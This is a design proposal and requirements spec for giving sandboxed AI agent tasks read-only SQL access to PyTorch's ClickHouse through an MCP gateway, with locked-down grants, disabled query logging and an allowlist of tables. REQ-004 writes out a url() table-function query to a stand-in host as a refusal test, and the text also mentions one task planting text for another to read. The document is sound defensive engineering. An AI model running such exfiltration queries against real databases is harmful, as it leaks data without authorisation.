# ClickHouse MCP service (proposal, not deployed)

**Invariant format:** tenx/v1

**Spec ID:** agent-sandbox-clickhouse-mcp

A sandbox task should be able to query PyTorch's HUD ClickHouse with its own SQL, as the
treehugger infra agent in pytorch-gha-infra does today, without its pod ever holding a
ClickHouse credential. This page proposes doing it as the sandbox's second MCP service,
following `docs/adding-an-mcp-service.md`, with ClickHouse's official MCP server. Nothing
here is deployed.

## Goals and non-goals

Goals, in priority order:

1. **Security.** The credential never reaches a task pod; nothing a task sends can write
   to ClickHouse, read outside the granted databases, or make ClickHouse send data
   anywhere; every call is attributable to a task.
2. **Simplicity.** Reuse the gateway, the grant and the deploy pattern the GitHub service
   already uses, and a server we pin and upgrade like `github-mcp-server`.
3. **Raw SQL.** A task writes its own queries and can discover the schema. A fixed list
   of queries would not be enough for an agent.

All data in PyTorch's ClickHouse is open source, so a task disclosing query results
through its outputs adds no risk. The allowlist below keeps out internal objects (other
users' query text, ClickHouse's own tables), not private data.

Non-goals:

- Write access of any kind. `access: read` stays the only value (`MCP_ACCESS`).
- Per-task database scoping. One ClickHouse user is one ceiling for every task the
  service is granted to (see *Grant*).
- `pytorch-hud` (HUD's curated triage tools and CI logs). It is a separate service with
  its own credential and egress, and its log tools keep files on the server, which a
  shared server cannot do safely. A possible follow-up.
- Grafana, the next service after this one.
- What a task does with query results. Its outputs and effects are governed by the
  sandbox's own controls, as for every data source: outputs return to the caller,
  effects run with the caller's token, and manifests that grant `clickhouse` are
  reviewed here.

## Approaches considered

| | Approach | Security | Simplicity | Verdict |
|---|---|---|---|---|
| A | No sandbox access: the calling workflow runs fixed queries and sends the results as input files | Best: nothing new in the sandbox | Simplest | Kept for callers whose queries are fixed; not an agent's raw SQL |
| B | HUD's named queries only: a server runs the reviewed queries in test-infra's `torchci/clickhouse_queries/` by name, with typed parameters | Very good: no SQL, no ClickHouse credential | One small server | Dropped: too limited for an agent |
| C | **Raw SQL through an MCP server behind the gateway, on a new read-only ClickHouse user** | Good: ClickHouse enforces read-only, the granted databases and the limits | The documented path for a new service | **Chosen** |
| D | ClickHouse Cloud's hosted MCP (`mcp.clickhouse.cloud`) | Weakest: a Cloud API key also carries organization tools (service management, billing), and calls leave for ClickHouse's service | No server to run, but coarse key scoping | Dropped |

Within C, the server is either ClickHouse's official `ClickHouse/mcp-clickhouse` or the
`izaitsevfb/clickhouse-mcp` server the treehugger agent uses. The next section compares
them.

## Which MCP server

**Decision:** the official `ClickHouse/mcp-clickhouse`. It is maintained by ClickHouse and
released regularly, enforces read-only itself, runs over authenticated HTTP, and ships an
image we can pin. Every capability it lacks against the custom server either needs access
a sandbox user must not have or does not work on a shared server (*Gaps* below).

### Side by side

Compared at `izaitsevfb/clickhouse-mcp` `5363e39` (the commit the treehugger agent pins; the
code has not changed since 2026-03-31, and the one later commit, on 2026-07-29, pins
`mcp<2`) and `ClickHouse/mcp-clickhouse` v0.10.0 (2026-12-11).

| | `izaitsevfb/clickhouse-mcp` | `ClickHouse/mcp-clickhouse` |
|---|---|---|
| Maintainer, license | One person's repository, no license | ClickHouse, Apache-2.0 |
| Releases | None; installed from a git commit | Tagged releases, an image on GHCR for each |
| Transport | stdio only | stdio, or HTTP that does not start without caller auth (a bearer token, or OAuth) |
| Health check | None | `/health`, unauthenticated, for Kubernetes probes |
| Read-only enforcement | None in the server: only the user's grants | `readonly=1` on every query unless `CLICKHOUSE_ALLOW_WRITE_ACCESS=true`, plus the user's grants |
| Run SQL | `run_clickhouse_query`: a small inline result, the full result written to `/tmp` | `run_query`: typed `{name:Type}` parameters bound server-side, a query timeout (`CLICKHOUSE_MCP_QUERY_TIMEOUT`) and a cap on the returned bytes (`CLICKHOUSE_MCP_MAX_RESULT_BYTES`) |
| Schema | `get_clickhouse_tables`, `get_clickhouse_schema` (`SHOW CREATE TABLE`) | `list_databases`; `list_tables` with paging, name filters, column metadata and each table's `create_table_query` |
| EXPLAIN | `explain_clickhouse_query` (plan, estimate) | `EXPLAIN ESTIMATE` and `DESCRIBE` through `run_query`, and any other `EXPLAIN` form, as a read-only query |
| Query timing | `run_clickhouse_query(measure_performance=true)`, `get_query_execution_stats` | None |
| HUD's named queries | `get_query_details` fetches one from GitHub | None |
| Docs search | `semantic_search_docs` (a FAISS index with Bedrock embeddings) | None |
| SQL lint | `lint_clickhouse_query` (sqlfluff) | None |

### Gaps, and why they do not justify the custom server

What only `izaitsevfb/clickhouse-mcp` offers, and what each would cost in the sandbox:

- **`get_query_execution_stats`** reads `system.query_log` across replicas to time HUD's
  queries. It needs `SELECT` on `system.query_log`, which holds every user's query text
  and is not something a task should read. Not worth it.
- **`measure_performance`** reports a query's duration and memory with caches off. Useful
  for tuning, not for answering questions; `EXPLAIN ESTIMATE` through `run_query` gives the
  rows and marks a query would read. Not worth a custom server.
- **`get_query_details`** fetches a named query's SQL from `raw.githubusercontent.com`.
  The server would need egress to GitHub, and a task can read the same file from a
  pytorch/test-infra checkout or the GitHub MCP service. Not needed.
- **`semantic_search_docs`** embeds with Bedrock, so the server would need AWS credentials
  and Bedrock access of its own, beside the sigv4 proxy the sandbox has for exactly that.
  Not worth it.
- **Results written to `/tmp`.** On a server shared by every task, the file is on the
  server's disk: the task that asked cannot read it, and another task's call could. It
  would have to be removed for the sandbox anyway.
- **`lint_clickhouse_query`** fails on all input, according to test-infra's
  `pytorch-clickhouse` skill. Nothing lost.

Beyond the tools, using the custom server would mean adding a license, an HTTP transport
that requires caller auth, read-only enforcement in the server and an image release
before the sandbox could pin it, then maintaining that fork. The official server already
has all four.

Strong reasons to revisit the decision: a capability a sandbox use case needs that the
official server cannot provide without access we would refuse anyway.

## Decisions from review

A security review of this proposal raised three main points and six smaller ones. Each with what we decided and why:

| Point | Decision | Why |
|---|---|---|
| Tasks share one ClickHouse user, so one task can read another's SQL in `system.user_query_log` (readable without any grant) and stop another's query by id | **Changed.** `log_queries = 0` in the user's settings profile, locked; no `SELECT` on `system.processes`; the gateway logs each call's SQL with its task (REQ-008); REQ-002 reworded; REQ-011 added | Without a query log, no task can read another's SQL or learn its query id, and the server's ids are random UUIDs it never returns. Fallback: one user per trust boundary |
| `SELECT` on whole databases also grants every table added later, and views can expose tables the user cannot read | **Changed.** An allowlist of reviewed ordinary tables in `clickhouse/grants.sql`, checked by the integration test (REQ-003, REQ-012) | `default` already holds `all_query_logs`, a `Merge` table over every user's query text; a table-level allowlist leaves it and any future table out |
| Read-only does not stop a task from putting query results into its outputs | **Declined** for this service, recorded as a non-goal | All data in PyTorch's ClickHouse is open source, so disclosing it adds no risk. What a task outputs is governed by the sandbox's controls for every data source, not per service |
| Refactoring the gateway for a second service could loosen the GitHub service's grant checks | **Part of the design.** *From one service to several*, REQ-013 | GitHub's schema and headers stay exactly as they are, tested, and the refactor lands before the ClickHouse service |
| One task could use up the shared hourly quota | **Acknowledged.** No change | The gateway already caps each task at 300 MCP calls per grant (`MCP_CALL_CAP`); the quota is sized in open question 1 |
| Logging the tool name does not say which query ran; avoid logging raw SQL | **Acknowledged.** No change | The gateway logs each `run_query` SQL on purpose (REQ-008): the data is open source, and with the user's query log off it is the only record |
| The bearer token crosses the cluster over plain HTTP | **Acknowledged.** No change | The GitHub service already does the same with a GitHub App token; encrypting gateway traffic, mTLS say, would be a sandbox-wide change |
| Egress by IP range and port is broad | **Acknowledged.** No change | OSDC's network policy cannot filter by hostname until it moves to Cilium; the server's host is fixed, and table functions are refused (REQ-004) |
| A digest pin does not prove the image is trustworthy | **Acknowledged.** No change | ClickHouse publishes no provenance to verify; a pin bump gets the same review as `github-mcp-server`'s |

The reviewer's second pass found no remaining architectural blockers and named five
security gates for production. They are in *Rollout*, each mapped to its requirements.
Three tightened acceptance criteria: REQ-011 now checks after a query finishes as well
as during it, and that task SQL cannot turn query logging back on; REQ-012 now checks
the allowlisted tables' engines as well as the grants.

## Design

```text
task pod --(signed grant)--> mcp-gateway --(Bearer <gateway token>)--> clickhouse-mcp-server --(read-only user)--> ClickHouse Cloud
```

### The ClickHouse user

A new user created for this service, not an existing one, so its grants are exactly the
ones below. It is the real authorization boundary: everything else (the server's
read-only mode, the gateway) could be wrong and the user must still hold.

- `SELECT` on an allowlist of reviewed tables, never on a whole database. A grant on
  `db.*` would also cover every table added to that database later, and `default`
  already holds two tables no task should read (below). The allowlist is a file of
  `GRANT` statements in this module (`clickhouse/grants.sql`), so adding a table is a
  reviewed change, and the integration test checks the user's grants against it
  (REQ-012). The listing tools show only these tables, so schema discovery stays inside
  the allowlist. A table joins the allowlist only if its data is open source and it is
  an ordinary table: no view, materialized view, `Merge` table, dictionary, or engine
  that reads an external source. The initial list:
  - `default`: `workflow_job`, `workflow_run`, `push`, `pull_request`,
    `pull_request_review`, `pull_request_review_comment`, `pull_label_event`, `issues`,
    `issue_comment`, `issues_label_event`, `job_annotation`, `merges`, `merge_bases`,
    `failed_test_runs`, `rerun_disabled_tests`, `test_run_s3`, `test_run_summary`,
    `queue_times_historical`, `crcr_level_audit`, `crcr_workflow_job`,
    `oot_workflow_job`. CI workflow, job, run, push, PR and issue data.
  - `materialized_views`: the target tables `workflow_job_by_completed_at`,
    `workflow_job_by_created_at`, `workflow_job_by_head_sha`, `workflow_job_by_started_at`,
    `workflow_jobs_on_main`, `workflow_run_by_created_at`, `workflow_run_by_head_sha`,
    `workflow_run_by_pr_num`, `workflow_run_by_run_started_at`, `pr_by_sha`,
    `push_by_sha`, `commit_authors`, `queued_runners`. Copies of `default`'s data sorted
    by other keys (commit, time, PR number), so queries on those filters stay cheap. No
    new data.
  - `ci`: `tests`, `environments`, `env_vars`, `owners`, `runs`, `runs_archive`, `health`,
    `test_cost`. The test hub: test catalog, environments, test-config flags, owners,
    one row per test attempt, health and test cost. `env_vars` holds only the flags torch
    registers with `TestEnvironment.def_flag` and `def_setting`, not a process's
    environment.
  - `benchmark`: `benchmark_regression_report`, `inductor_torch_dynamo_perf_stats`,
    `inductor_torchao_perf_stats`, `oss_ci_benchmark_metadata`,
    `oss_ci_benchmark_torchinductor`, `oss_ci_benchmark_v3`, `torchbench_userbenchmark`.
    Benchmark results and regression reports.
  - `infra_metrics`: `cloudwatch_metrics`, fleet and autoscaler metrics.
  - `vllm`: `vllm_buildkite_agents`, `vllm_buildkite_builds`, `vllm_buildkite_jobs`.
    vLLM's Buildkite CI agents, builds and jobs.

  Not granted:
  - `default.all_query_logs`: a `Merge` table over `system.query_log`, so every user's
    query text.
  - `default._clickhouse_internal_analyzer_broken_queries` and its view: ClickHouse's
    record of failed queries, with their ids and errors.
  - Materialized views themselves (the `*_mv` objects): their target tables above carry
    the same rows, and five of the views run as their creator (`SQL SECURITY DEFINER`).
  - Dictionaries (`default.workflow_run_dict`, `default.workflow_events_dict`): they need
    `dictGet` as well, and their data is already in `default.workflow_run`.
  - `default.servicelab_torch_dynamo_perf_stats` (outdated), `default.summtt` (an empty
    test table), `ci.schema_migrations` and leftover `.tmp.inner_id.*` tables.
  - The databases `misc` (it holds cost data in `runner_cost`), `tests` (deprecated;
    `ci` replaces it), `fortesting` (scratch tables) and `errors`, and `system` beyond
    what the listing tools need.

  Every granted table is a `MergeTree`-family table (`SharedMergeTree`,
  `SharedReplacingMergeTree` or `SharedAggregatingMergeTree` on ClickHouse Cloud), so none
  reads an external source (S3, URL, MySQL and the like) or another table. The
  integration test checks this on every deploy (REQ-012), so a table later recreated as
  a view or a `Merge` table fails it.
- No privilege on external sources: none of the `SOURCES` group (`URL`, `S3`, `REMOTE`,
  `FILE` and the rest), which a service with read/write grants enabled (25.7 and later)
  shows as `READ` and `WRITE` on each source, and no `CREATE TEMPORARY TABLE`. Table
  functions such as `url()` then cannot send data out of ClickHouse or read anything new
  into it.
- No writes, no DDL, no `KILL QUERY`, no access management, no dictionaries outside the
  granted databases.
- Read-only and resource limits fixed in a settings profile with constraints a query
  cannot raise: execution time, memory, rows and bytes read, result rows, threads.
- A quota on queries and rows read per hour, so one task in a loop cannot use up the
  service.
- `log_queries = 0` in the same settings profile, with a constraint a query cannot
  change, and no `SELECT` on `system.processes`. Every task shares this one user, so
  ClickHouse cannot tell tasks apart:
  - `system.user_query_log` shows a user its own query log without any grant. With
    logging on, any task could read every other task's SQL, and a task handling
    untrusted input could plant text there for a later, more trusted task to read.
  - A read-only user can stop its own queries by id, so any task could stop another's
    if it learned the id. With logging off, ids appear nowhere a task can read: the
    server makes each one a random UUID and keeps it in its own log only.

  The audit trail moves to the gateway, which logs each call's SQL with its task (REQ-008).
  If the profile cannot hold `log_queries = 0`, the fallback is one ClickHouse user per
  trust boundary (per manifest, say), which isolates manifests but not tasks under one
  manifest.

Its password lives in a Kubernetes Secret only the ClickHouse MCP server mounts.

### The server

`kubernetes/base/clickhouse-mcp-server.yaml`: `ghcr.io/clickhouse/mcp-clickhouse` at a
release pinned by digest, with a comment naming the version and the date it was checked,
like `github-mcp-server`. HTTP transport, `CLICKHOUSE_ALLOW_WRITE_ACCESS=false`,
`CLICKHOUSE_ALLOW_DROP=false`, chDB off, a query timeout and a result cap at or below the
user's limits, and `CLICKHOUSE_MCP_AUTH_TOKEN` from its Secret. Non-root, read-only root
filesystem, two replicas and a PodDisruptionBudget, on the base nodes, in `quota.yaml` and
`_standing_pods()` like the GitHub server.

### The gateway

A `ClickHouseCredentials` in `mcp-gateway/gateway_credentials.py` and a `clickhouse` entry
in `gateway.service_table()`. `header()` returns `Bearer <token>`, the same random token
the server requires, from the gateway's Secret; `prepare()` raises `NotConfigured` when that
token is absent. The gateway already drops every header a task sends but the protocol's
own. For `run_query` it also logs the call's SQL, cut to a bound, beside the task id: the
only record of the sandbox's queries, since the user's own query log is off.

#### From one service to several

The gateway, the grant and the manifest were written for GitHub alone, and this service
is the first other one, so part of this design is refactoring them to serve more than one
MCP type. Three GitHub-only parts become per service:

- **The grant schema.** `_service()` in `gateway_grants.py` requires `repos` and
  `toolsets` of every service, `_mcp_services()` in `dispatcher/manifest.py` accepts only
  GitHub's fields, and `McpService` and `dispatcher/mcp_grant.py` carry only those. Each
  service gets its own schema: its fields, which are required, and its ceiling. GitHub's
  is today's, unchanged; ClickHouse's is `access` alone.
- **The headers sent upstream.** `_forward()` in `gateway.py` sends GitHub's
  `X-MCP-Toolsets`, `X-MCP-Readonly` and `X-MCP-Exclude-Tools` to every upstream. Each
  `Credentials` returns its service's whole header set instead: GitHub's those three and
  its token, ClickHouse's only `Authorization`.
- **The service table.** `gateway.service_table()` maps each service to its URL and
  `Credentials`, as it does for GitHub.

The refactor must leave GitHub exactly as it is: the same grants accepted and refused,
the same headers sent, its existing tests unchanged (REQ-013). It is the one part of this
design that touches a service already in use, so it lands, with those tests, before the
ClickHouse service does.

### Grant

`dispatcher/manifest.py`: `clickhouse` in `MCP_SERVICES`. A grant names the service and
`access` (`read`). It has no `repos` or `toolsets`: `run_query` takes any SQL, so no
per-request field could limit which databases a query reads, and a field nothing enforces
limits nothing. The user's grants are the ceiling and the grant. `mcp_grant.py`,
`McpService` and `_mcp_services()` give each service its own fields; GitHub's stay as they
are. A manifest that grants `clickhouse` uses `claude-code` or `pi` (`MCP_HARNESSES`); the
tools appear as `mcp__clickhouse__run_query`, `mcp__clickhouse__list_databases` and
`mcp__clickhouse__list_tables`.

### Network

`kubernetes/base/networkpolicy.yaml`: the server takes ingress from `app: mcp-gateway` only
on its port, the gateway gains egress to that port, and the server's egress is DNS and
the ClickHouse Cloud HTTPS port (8443), written as `ipBlock`s like the GitHub server's
443 rule. Task pods get nothing new.

### Rollout

The server's and the gateway's Secrets go on every cluster that deploys this module
before the PR merges, or that cluster's first deploy fails its integration test.

Production gates. The service grants nothing on a production cluster until each of these
is green on meta-staging-aws-ue1:

| Gate | Requirements |
|---|---|
| Tasks cannot see each other's queries, during or after execution | REQ-011 |
| Task SQL cannot turn query logging back on | REQ-011 |
| The user's grants, and the engines of its tables, match the reviewed allowlist | REQ-003, REQ-012 |
| External sources and writes are refused | REQ-002, REQ-004 |
| GitHub's existing security tests pass unchanged | REQ-013 |

## Requirements

### REQ-001: No ClickHouse credential reaches a task pod

**Applies when:** A task runs under a manifest that grants `clickhouse`, on any cluster.

**Obligation:** The ClickHouse user's password and the server's bearer token MUST NOT be
present anywhere a task pod can read.

**Acceptance criteria:** Neither value is in the task pod's environment, files, mounted
volumes or MCP configuration; the password is mounted only by the ClickHouse MCP server
and the bearer token only by that server and the gateway.

**Verification needs:** Inspect the pod templates, Secrets and their mounts, and the MCP
configuration each harness writes; the GitHub service's existing pod-contract checks
extended to the new Secrets.

### REQ-002: ClickHouse refuses every write from the service's user

**Applies when:** Any statement reaches ClickHouse as the service's user, whatever the
server's flags.

**Obligation:** ClickHouse MUST refuse writes, DDL, access management and stopping another
user's query from the user.

**Acceptance criteria:** An `INSERT`, `CREATE`, `ALTER`, `DROP`, `TRUNCATE` and `GRANT`,
and a `KILL QUERY` naming another user's running query, each sent directly as the user
(not through the server), fails with an access error and changes nothing. Stopping the
user's own queries, which ClickHouse allows any read-only user, is REQ-011's concern.

**Verification needs:** A runtime check against ClickHouse with the user's credential,
once at creation and after any change to its grants or profile.

### REQ-003: The user reads only allowlisted tables

**Applies when:** A query from the service's user names a table or view, including one
added to a granted database after the user was created.

**Obligation:** ClickHouse MUST refuse a read of any table or view outside the allowlist
(*The ClickHouse user*).

**Acceptance criteria:** A `SELECT` from an allowlisted table in each database succeeds; a
`SELECT` from `default.all_query_logs`, `system.query_log`, a `*_mv` view, a table in
`misc`, and a table created in `default` after the grants, each fails with an access
error; `list_tables` on `default` returns only allowlisted tables.

**Verification needs:** A runtime check with the user's credential, including one table
created in `default` on staging for the test and dropped after it.

### REQ-004: No table function sends data out of ClickHouse

**Applies when:** A query from the service's user calls a table function that reaches
outside the service, such as `url()`, `s3()` or `remote()`.

**Obligation:** ClickHouse MUST refuse the call.

**Acceptance criteria:** `SELECT * FROM url('https://example.com/?d=1', CSV, 'x String')`
and the `s3()` and `remote()` equivalents fail with an access error, and no request leaves
ClickHouse.

**Verification needs:** A runtime check with the user's credential; inspect the user's
effective grants for any `SOURCES` privilege, `READ` or `WRITE` on a source, or
`CREATE TEMPORARY TABLE`, including through roles.

### REQ-005: A query cannot raise the user's resource limits

**Applies when:** A query from the service's user asks for more time, memory or rows than
the profile allows, including with a `SETTINGS` clause.

**Obligation:** ClickHouse MUST hold the profile's limits.

**Acceptance criteria:** A query over each limit fails or is cut at the limit; a
`SETTINGS` clause raising a limit fails; the quota refuses queries past its hourly count.

**Verification needs:** Inspect the settings profile, its constraints and the quota; a
runtime check for at least the execution-time limit and a `SETTINGS` override.

### REQ-006: The server answers only the gateway

**Applies when:** An HTTP request reaches the ClickHouse MCP server's MCP endpoint.

**Obligation:** The server MUST refuse a request without the gateway's bearer token.

**Acceptance criteria:** A JSON-RPC request to the MCP path without `Authorization`, or
with another token, returns 401; the same request with the gateway's token succeeds.
`/health` stays unauthenticated for probes.

**Verification needs:** A runtime check against the deployed server; inspect that the
server's HTTP mode is configured with `CLICKHOUSE_MCP_AUTH_TOKEN` and not with auth
disabled.

### REQ-007: Only granted tasks reach the service

**Applies when:** A task calls the gateway at `/clickhouse/mcp`.

**Obligation:** The gateway MUST forward the call only when the task's signed grant names
`clickhouse`.

**Acceptance criteria:** A task whose grant lacks `clickhouse`, or that sends no grant,
gets a refusal and no request reaches the server; a granted task's call reaches it.

**Verification needs:** Gateway unit tests for both cases; the integration test for the
granted case.

### REQ-008: Every call is attributable to a task

**Applies when:** The gateway forwards a call to the ClickHouse MCP server.

**Obligation:** The gateway MUST log the call with the task it came from and, for
`run_query`, the SQL it carries.

**Acceptance criteria:** Each forwarded call has a gateway log line with the task id, the
service `clickhouse` and the tool name; a `run_query` call's line also has its SQL, cut to
a stated bound.

**Verification needs:** Gateway unit tests on the log fields; one log line checked after
the integration test's call.

### REQ-009: The server is pinned

**Applies when:** The ClickHouse MCP server is deployed.

**Obligation:** The deployment MUST name an exact release of the official image by digest.

**Acceptance criteria:** The image reference in `clickhouse-mcp-server.yaml` is
`ghcr.io/clickhouse/mcp-clickhouse:<version>@sha256:<digest>`, with a comment naming the
version and the date it was checked.

**Verification needs:** Source inspection; a test like `dispatcher/test_mcp_deploy.py`'s
for the GitHub server.

### REQ-010: A real query works on staging

**Applies when:** The module deploys to a cluster.

**Obligation:** The integration test MUST run one task that reads one known record
through the gateway with `mcp__clickhouse__run_query`.

**Acceptance criteria:** The `test-agent-sandbox` step fails unless the task's
`execution_file` shows a successful `mcp__clickhouse__run_query` call returning the known
record.

**Verification needs:** A capability manifest granting `clickhouse` and a step in
`osdc/integration-tests/workflows/integration-test.yaml.tpl`; a green run on
meta-staging-aws-ue1.

### REQ-011: Tasks cannot see or stop each other's queries

**Applies when:** Two tasks granted `clickhouse` run at the same time, or one after the
other, under the same ClickHouse user.

**Obligation:** A task MUST NOT be able to read another task's SQL or query id from
ClickHouse, or stop another task's query.

**Acceptance criteria:**
- On staging, while task A runs a slow query, task B finds none of A's queries in
  `system.user_query_log`, `system.query_log`, `system.processes` or `SHOW PROCESSLIST`
  (each empty for A's queries or refused). A's query completes.
- After A's query finishes and the query log has flushed (at least
  `flush_interval_milliseconds`, 7.5 seconds by default), B checks the same four places
  again and still finds none of A's queries.
- `SET log_queries = 1`, and a query ending in `SETTINGS log_queries = 1`, each sent as
  the user, fails with a settings-constraint error, and the query does not run.
- No `run_query` response carries a query id.

**Verification needs:** Inspect the settings profile (`log_queries = 0` and its
constraint) and the user's grants; a two-task runtime test on staging, during and after
A's query; inspect the server's `run_query` response format at the pinned release.

### REQ-012: The user's grants are exactly the reviewed allowlist

**Applies when:** The module deploys to a cluster, after the user's grants were changed by
hand or not at all.

**Obligation:** The integration test MUST fail when the user's grants differ from
`clickhouse/grants.sql`, or when an allowlisted table is not a `MergeTree`-family table.

**Acceptance criteria:**
- A task runs `SHOW GRANTS` through `mcp__clickhouse__run_query`; the step fails unless
  the result equals the file's statements, nothing missing and nothing extra, roles
  included.
- The task reads `engine` from `system.tables` for every allowlisted table; the step
  fails unless each one matches `Shared%MergeTree`. A view, materialized view, `Merge`,
  `Distributed`, `Dictionary` or external-source engine fails it.

**Verification needs:** Source inspection of the step and the file; a green run on
meta-staging-aws-ue1, a red one with an extra grant added on staging, and a red one with
an allowlisted name pointing at a view on staging.

### REQ-013: Each service's grant has its own schema, and GitHub's is unchanged

**Applies when:** The dispatcher loads a manifest granting MCP services, or the gateway
verifies a task's grant and forwards its call, after the refactor to several services.

**Obligation:** The dispatcher and the gateway MUST check each granted service against that
service's own schema, and GitHub's accepted grants and forwarded headers MUST be the same
as before the refactor.

**Acceptance criteria:** A grant naming an unknown service, carrying a field its service
does not define, missing one it requires, or asking for an `access` other than `read` is
refused. A GitHub grant without `repos` or `toolsets` is refused. A GitHub call still
carries `X-MCP-Toolsets`, `X-MCP-Readonly` and `X-MCP-Exclude-Tools` as before, and a
ClickHouse call carries only `Authorization`. GitHub's existing dispatcher and gateway
tests pass without edits.

**Verification needs:** Unit tests in `dispatcher/` and `mcp-gateway/` for each case; the
existing GitHub tests run unmodified; the integration test's GitHub MCP step stays green.

## Open questions

1. **Limit values** (REQ-005). The profile's execution time, memory, rows read, result
   rows and threads, and the quota's queries and rows per hour.
2. **ClickHouse Cloud IP access list.** Whether the service restricts source addresses;
   if it does, each cluster's NAT addresses need adding.
3. **Readonly mode.** The server sets `readonly=1` on each query; check on staging that a
   user whose profile already fixes read-only accepts that, or choose the profile's
   `readonly` value so it does.
4. **Query logging off** (REQ-011). Check on staging that the settings profile holds
   `log_queries = 0` against a query's `SETTINGS`. If it cannot, take the fallback in
   *The ClickHouse user* and revise REQ-011 to isolate manifests only.
